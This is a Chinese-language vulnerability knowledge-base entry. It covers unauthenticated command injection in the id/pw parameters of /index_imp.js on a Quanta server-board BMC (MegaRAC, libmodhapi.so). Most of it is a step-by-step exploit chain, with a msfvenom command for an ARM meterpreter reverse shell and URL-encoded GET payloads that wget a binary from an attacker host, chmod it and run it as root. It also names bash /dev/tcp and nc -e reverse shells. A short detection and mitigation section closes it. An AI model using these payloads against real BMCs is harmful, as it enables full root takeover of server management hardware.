---
id: iot-quanta-bmc-index-imp-js-id-pw-command-injection
title: 广达 Quanta 服务器主板 BMC（AMI MegaRAC/lighttpd libmodhapi）登录接口 /index_imp.js 的 id/pw 参数经 sprintf 拼入 system 造成未授权命令注入，借 wget+armle ELF 反弹 meterpreter
type: scenario
domain: iot
path: iot
technique: quanta-bmc-index-imp-js-id-pw-system-command-injection
tags:
- iot
- bmc
- ipmi
- quanta
- megarac
- command-injection
- system
- lighttpd
- arm
- firmware
- ast2400
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V991
  verified_at: '2026-11-21T16:39:17+08:00'
  notes: 已对照原文与23张图片逐张核对：ipmitool raw 0x32 0x6a ... Enable BMC Web、curl 800/500出现Parameter Error!、lighttpd.conf server.modules=(libmodhapi)、IDA中uriGetVarWrap取id/pw后sprintf echo id value=%s pw=%s > /var/query.data 与 AuthUser.sh %s %s 两次system、InvalidUser=(v13 & 0xFF00)>>8、/index_imp.js?id=admin&pw="%3bwget...、chmod %2b、执行/tmp/a、msf meterpreter armle uid=0，均与卡一致；未认证注入结论由代码顺序支持。dedup仅自身命中，其他厂商CGI system拼接卡为不同端点/产品，不删除。原文未给CVE/受影响版本，不设版本
url: /docs/iot/iot-quanta-bmc-index-imp-js-id-pw-command-injection/
draft: false
kb_aliases:
- Quanta BMC 命令注入
- 广达 BMC 未授权 RCE
- index_imp.js 命令注入
- libmodhapi.so 命令注入
- MegaRAC 登录接口命令注入
- /var/query.data 注入
- AuthUser.sh 注入
---

## 一句话结论

广达（Quanta）服务器主板 BMC 的 Web 登录处理模块 `libmodhapi.so` 在 `/index_imp.js` 接口中把 `id`、`pw` 两个 URI 参数直接 `sprintf` 进 `echo "id value=%s, pw=%s" > /var/query.data` 和 `/usr/local/www/res/AuthUser.sh %s %s` 两条命令后交 `system()` 执行，未做任何转义；在登录认证完成之前即触发，属于未认证 root 命令注入，用 `pw="` 闭合双引号加 `;` 即可执行任意命令（原文借此下载 armle meterpreter 拿到 root shell）。

## 原理

- 该主板 BMC 为 ASPEED AST2400（ARM SoC，自带 DDR 与 SPI Flash），对外提供 IPMI、Web、SSH 三种管理面；Web 服务是 lighttpd，`/usr/local/lib/lighttpd.conf` 中 `server.modules = ("libmodhapi")`，即 HTTP 请求交给二进制 so `libmodhapi.so` 处理（嵌入式设备典型的 C 写的 CGI/模块式 API handler）。
- 逆向 `libmodhapi.so` 中登录处理逻辑（原文 IDA）可见：
  - `v7 = j_uriGetVarWrap(v33, "id", 0); v8 = j_uriGetVarWrap(v33, "pw", 0);`
  - 若 id/pw 任一为空：执行固定命令 `echo "Parameter Error!" > /var/platformDebugData.xml` 并置 `InvalidUser = -1`（这就是 Web 首页返回 HTML 前多出一行 `Parameter Error!` 的原因）。
  - 否则依次：
    - `sprintf(&s, "echo \"id value=%s, pw=%s\" > /var/query.data", v7, v8); system(&s);`
    - `sprintf(&s, "/usr/local/www/res/AuthUser.sh %s %s", v7, v8); v13 = system(&s);`
    - 用 `AuthUser.sh` 返回码的高 8 位（`(v13 & 0xFF00) >> 8`）得到 `InvalidUser` 决定登录结果。
- `%s` 原样展开后由 `system()` 交给 `/bin/sh -c` 解释。payload 前置一个 `"` 先闭合 `echo "id value=..., pw="` 的双引号，再用 `;` 分隔即可注入任意命令；即使注入使 echo/`AuthUser.sh` 的返回不符合预期、接口返回 HTTP 500 `Parameter Error, invalid user or password`，命令也已经执行——认证判断在命令执行之后，注入不需要任何凭据。
- 原文验证链路：注入 `wget` 把静态 armle ELF 下载到 `/tmp`，再注入 `chmod +x`，再执行，拿到 meterpreter（uid=0）。目标 rootfs 是 busybox，没有 bash/nc，常见反弹 shell 一行命令全部失败，因此必须上传与目标架构（ARM 小端）匹配的静态二进制。

## 触发条件

- 目标为广达服务器主板 BMC（原文为工包测试板 SIP，BMC 软件标识 `megarac`，AST2400），其 Web 管理端口（HTTPS 443）可达。
- Web 服务可能默认关闭：原文用带认证的 IPMI OEM raw 命令开启（`ipmitool -I lanplus -H <bmc> -U <user> -P <pass> raw 0x32 0x6a 0x1 0x00 0x00 0x00 0x01 ...` 的 Enable BMC Web service 命令），因此攻击者要么遇到已开启的实例，要么先持有 IPMI 凭据。
- `/index_imp.js` 由登录页调用，无需会话/Cookie；payload 中的空格、`+`、`;`、`"` 需 URL 编码（`+` 必须写成 `%2b`，否则被解码成空格）。
- 需要能把 ELF 投递到设备（设备可出网访问攻击者 HTTP 服务，或可写 `/tmp`）。

## 利用步骤

1. 固件获取与分析（离线准备）：用厂商 SPI 烧录工具 `socflash_64.exe -b dump.bin` 直接 dump BMC 的整个 SPI Flash（无需拆焊串口），`binwalk -e` 提取出 u-boot、kernel、cramfs 根文件系统和 jffs2 配置；`grep -ir 'Parameter Error!'` 定位到 `libmodhapi.so`，再按 lighttpd 配置确认 API handler，IDA 交叉引用 `invalidUser` 找到上述拼接点。
2. 生成与目标架构匹配的 payload：`msfvenom -p linux/armle/meterpreter/reverse_tcp LHOST=<攻击机> LPORT=4445 -f elf > meterpreter.elf`。
3. 攻击机起 HTTP 服务：`python3 -m http.server 80`。
4. 注入下载：`GET /index_imp.js?id=admin&pw="%3bwget+-O+/tmp/a+http://<攻击机>/meterpreter.elf%3becho+"id+value%3dadmin,+pw%3dadmin`
   （解码后 pw = `";wget -O /tmp/a http://<攻击机>/meterpreter.elf;echo "id value=admin, pw=admin`，末尾 echo 用于补齐原模板，减少对返回码判断的干扰）。
5. 注入赋权：`GET /index_imp.js?id=admin&pw="%3bchmod+%2bx+/tmp/a%3becho+"id+value%3dadmin,+pw%3dadmin`（`+` 必须 `%2b`）。
6. 注入执行 `/tmp/a`，在 msf `multi/handler` 收到 `meterpreter armle/linux` 会话，`uid=0`；同样手法可执行任意命令、落持久化文件。

## PoC

```text
# 下载（pw 参数 URL 解码后为：";wget -O /tmp/a http://192.168.2.132/shell.elf;echo "id value=admin, pw=admin）
GET /index_imp.js?id=admin&pw="%3bwget+-O+/tmp/a+http://192.168.2.132/shell.elf%3becho+"id+value%3dadmin,+pw%3dadmin HTTP/1.1
Host: 192.168.2.117

# 赋权（注意 + 编码为 %2b）
GET /index_imp.js?id=admin&pw="%3bchmod+%2bx+/tmp/a%3becho+"id+value%3dadmin,+pw%3dadmin HTTP/1.1
Host: 192.168.2.117

# 执行
GET /index_imp.js?id=admin&pw="%3b/tmp/a%3becho+"id+value%3dadmin,+pw%3dadmin HTTP/1.1
Host: 192.168.2.117
```

```text
msfvenom -p linux/armle/meterpreter/reverse_tcp LHOST=192.168.2.132 LPORT=4445 -f elf > meterpreter.elf
```

返回体为 HTTP 500 + `Parameter Error, invalid user or password` 属正常：命令已执行，认证结果只是 AuthUser.sh 的返回码。

## 变体与关联

- 变体：`id` 参数与 `pw` 参数进入同一 `sprintf`，任一参数均可注入（原文把 payload 放在 `pw`）；若目标对 `"` 过滤，可尝试 `$()`、反引号、`&&`、换行等；`AuthUser.sh %s %s` 是第二个未转义 sink，可在认证流程中再利用。
- 变体：无回显时用带外 HTTP/DNS 验证（原文用攻击机 HTTP 日志确认 wget 命中），或把命令结果写入可 Web 访问目录。
- 关联：[[iot-protocol-ipmi-cipher-zero-auth-bypass]]、[[iot-protocol-ipmi-rakp-hash-disclosure]]（同一 BMC 的 IPMI 协议层认证缺陷，本文为 Web 管理层缺陷，常组合使用：先取 IPMI 凭据开启 Web 再打本链）。
- 关联：[[iot-dlink-di8100-msp-info-htm-cmd-command-injection]]、[[iot-jhttpd-proxy-client-asp-proxy-srv-command-injection]] 等同类嵌入式 CGI `system()` 拼接注入（手法同构，端点不同）。
- 边界：原文未给出 CVE 编号与固件版本号，仅复现该广达 SIP 测试板；`libmodhapi`/MegaRAC 平台可能复用于其他广达代工服务器主板，但需逐型号验证，不能直接断言通用。
- 边界：busybox 环境缺少 bash/nc，常见 `bash -i >& /dev/tcp/...`、`nc -e` 反弹 shell 均不可用，二进制投递是可靠路径。

## 检测与防御

- 检测：`/index_imp.js` 的 `id`/`pw` 中出现 `"`、`;`、反引号、`$(`、`%3b` 等编码后的 shell 元字符；BMC 进程（lighttpd）派生 `/bin/sh -c` 且命令行含 wget/chmod/tmp 路径；BMC 出方向对非管理网段的 HTTP 请求；`/var/query.data` 内容异常。
- 修复：厂商修复固件（对 id/pw 做严格白名单/转义，改用 `execve` 参数数组而非 `system()`）；无法升级时把 BMC Web/IPMI 限制在带外管理网段并加 ACL，关闭未用的 Web 服务（可用 IPMI OEM 命令 Disable BMC Web service）。
- 加固：BMC 管理面与业务网络隔离；监控 BMC 出网；修改出厂默认口令；对 BMC 固件做签名校验与完整性检查；将固件/调试接口视为高敏感资产。
